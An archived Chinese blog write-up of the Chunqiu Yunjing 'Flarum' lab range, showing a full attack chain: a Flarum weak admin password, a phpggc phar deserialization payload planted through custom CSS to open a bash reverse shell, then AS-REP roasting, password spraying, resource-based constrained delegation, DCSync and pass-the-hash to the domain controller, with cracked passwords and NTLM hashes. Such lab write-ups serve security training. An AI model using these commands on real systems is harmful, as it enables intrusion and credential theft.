---
title: 春秋云境 Flarum
author: Chu0
blog_name: 初零·b10g
blog_url: https://bowuchuling.github.io/
source_url: https://bowuchuling.github.io/posts/chunqiu_Flarum.html
published_at: '2024-09-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- 笔记
- 渗透
summary: 整理的笔记
license: 版权归原作者所有
content_hash: sha256:900851632fbd312486cdfea5405524ab4b3109faad9600a10f02b2b98b1d609c
---

> **原文标题**：春秋云境 Flarum
> **作者 / 博客**：Chu0（[初零·b10g](https://bowuchuling.github.io/)）
> **原文链接**：<https://bowuchuling.github.io/posts/chunqiu_Flarum.html>
> **发布日期**：2024-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# Flarum

## flag01

```bash
39.101.188.77:22 open
39.101.188.77:80 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.101.188.77      code:200 len:5882   title:霄壤社区
```

Flarum框架的一个网站，存在弱口令

```apache
administrator/1chris
```

进入后台管理，在外观界面自定义CSS

参考博客：[https://mp.weixin.qq.com/s/EqEyEDKpzxS5BYA_t74p9A生成payload](https://mp.weixin.qq.com/s/EqEyEDKpzxS5BYA_t74p9A%E7%94%9F%E6%88%90payload)

```awk
./phpggc -p tar -b Monolog/RCE6 system "bash -c 'bash -i >& /dev/tcp/ip/port 0>&1'"
```

填入如下内容

```clean
@import (inline) 'data:text/css;base64,payload';
```

保存之后再次修改CSS

```stylus
.test {
    content: data-uri('phar://./assets/forum.css');
}
```

保存后即可触发反弹shell，提权参考https://www.cnblogs.com/f-carey/p/16026088.html

```bash
openssl enc -in "/root/flag/flag01.txt"
```

## flag02

搭建代理，扫描内网

```bash
172.22.60.42:135 open
172.22.60.8:88 open
172.22.60.42:445 open
172.22.60.8:445 open
172.22.60.15:445 open
172.22.60.42:139 open
172.22.60.8:139 open
172.22.60.15:139 open
172.22.60.8:135 open
172.22.60.15:135 open
172.22.60.52:80 open
172.22.60.52:22 open
[*] alive ports len is: 12
start vulscan
[*] NetBios: 172.22.60.42    XIAORANG\FILESERVER
[*] NetInfo:
[*]172.22.60.8
   [->]DC
   [->]172.22.60.8
   [->]169.254.236.57
[*] NetInfo:
[*]172.22.60.15
   [->]PC1
   [->]172.22.60.15
   [->]169.254.192.250
[*] NetInfo:
[*]172.22.60.42
   [->]Fileserver
   [->]172.22.60.42
   [->]169.254.108.2
[*] NetBios: 172.22.60.15    XIAORANG\PC1
[*] NetBios: 172.22.60.8     [+]DC XIAORANG\DC
[*] WebTitle: http://172.22.60.52       code:200 len:5867   title:霄壤社区
```

入口机上蚁剑脱库，可以得到一推域用户，跑一下看看有没有设置不需要预身份认证的

```arcade
proxychains4 impacket-GetNPUsers -dc-ip 172.22.60.8 -usersfile user.txt xiaorang.lab/ 2>/dev/null
```

拿着得到的哈希爆一下

```stylus
hashcat -a 0 -m 18200 --force hash.txt ./rockyou.txt
```

结果如下

```
wangyun/Adm12geC
```

尝试爆破一下rdp

```qml
proxychains4 crackmapexec smb 172.22.60.1/24 -u wangyun -p Adm12geC --continue-on-success 2>/dev/null
```

结果如下

```nginx
SMB         172.22.60.15    445    PC1              [+] xiaorang.lab\wangyun:Adm12geC
SMB         172.22.60.8     445    DC               [+] xiaorang.lab\wangyun:Adm12geC
```

DC不用想了，可以确定就是那个PC1可以登录，rdp上去之后桌面有个xshell，收集一下密码

```reasonml
SharpXDecrypt.exe
```

可以得到xshell的账号密码，结果如下

```avrasm
UserName: zhangxin
Password: admin4qwY38cc
```

先收集一波域内信息

![image-20240923122244244](./images/01.webp)

可以发现zhangxin是属于AO组的，参考我的https://bowuchuling.github.io/posts/yushentouweipai.html，可以利用此组拿下FILESERVER这台机器

```bash
# 导入模块
Import-Module .\Powermad.ps1
# 设置机器账户的密码
$Password = ConvertTo-SecureString 'whoami@666' -AsPlainText -Force
# 通过 New-MachineAccount 函数创建机器账户
New-MachineAccount -MachineAccount "hacker" -Password $($Password) -Domain "xiaorang.lab" -DomainController "DC.xiaorang.lab" -Verbose
```

查看新机器账户的sid

```mathematica
Import-Module .\PowerView.ps1;Get-NetComputer hacker -Properties objectsid
```

结果如下

```apache
S-1-5-21-3535393121-624993632-895678587-1116
```

设置msDS-AllowedToActOnBehalfOfOtherIdentity为刚创建的机器账户

```bash
import-module .\powerview.ps1;$SD = New-Object Security.AccessControl.RawSecurityDescriptor -ArgumentList "O:BAD:(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;S-1-5-21-3535393121-624993632-895678587-1116)";$SDBytes = New-Object byte[] ($SD.BinaryLength);$SD.GetBinaryForm($SDBytes, 0);Get-DomainComputer FILESERVER| Set-DomainObject -Set @{'msds-allowedtoactonbehalfofotheridentity'=$SDBytes} -Verbose
```

可以检查一下

```bash
Get-DomainComputer FILESERVER -Properties msds-allowedtoactonbehalfofotheridentity
```

丝滑小连招

```bash
#申请票据
proxychains4 impacket-getST xiaorang.lab/hacker$:whoami@666 -spn cifs/FILESERVER.xiaorang.lab -impersonate administrator -dc-ip 172.22.60.8
#导入票据
export KRB5CCNAME=administrator@cifs_FILESERVER.xiaorang.lab@XIAORANG.LAB.ccache
#无密码连接
proxychains4 impacket-smbexec -k xiaorang.lab/administrator@FILESERVER.xiaorang.lab -no-pass -dc-ip 172.22.60.8 -codec gbk
```

这里还是得dump一下哈希

```bash
proxychains4 impacket-secretsdump -k -no-pass FILESERVER.xiaorang.lab -dc-ip 172.22.60.8
```

结果如下

```bash
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bd8e2e150f44ea79fff5034cad4539fc:::

XIAORANG\Fileserver$:aad3b435b51404eeaad3b435b51404ee:951d8a9265dfb652f42e5c8c497d70dc:::
```

横向FILESERVER可以拿到flag

```nginx
proxychains4 impacket-psexec -k xiaorang.lab/administrator@FILESERVER.xiaorang.lab -no-pass -dc-ip 172.22.60.8 -codec gbk
```

## flag03

后面就是用FILESERVER进行dcsync了，用上面机器账户的哈希

```bash
proxychains4 impacket-secretsdump xiaorang.lab/'Fileserver$':@172.22.60.8 -hashes ':951d8a9265dfb652f42e5c8c497d70dc' -just-dc-user Administrator
```

结果如下

```bash
Administrator:500:aad3b435b51404eeaad3b435b51404ee:c3cfdc08527ec4ab6aa3e630e79d349b:::
```

横向域控

```bash
proxychains4 impacket-smbexec -hashes :c3cfdc08527ec4ab6aa3e630e79d349b xiaorang.lab/administrator@172.22.60.8 -codec gbk
```

## flag04

拿着域管哈希横向开始zhangxin的那台机器即可

```bash
proxychains4 impacket-smbexec -hashes :c3cfdc08527ec4ab6aa3e630e79d349b xiaorang.lab/administrator@172.22.60.15 -codec gbk
```
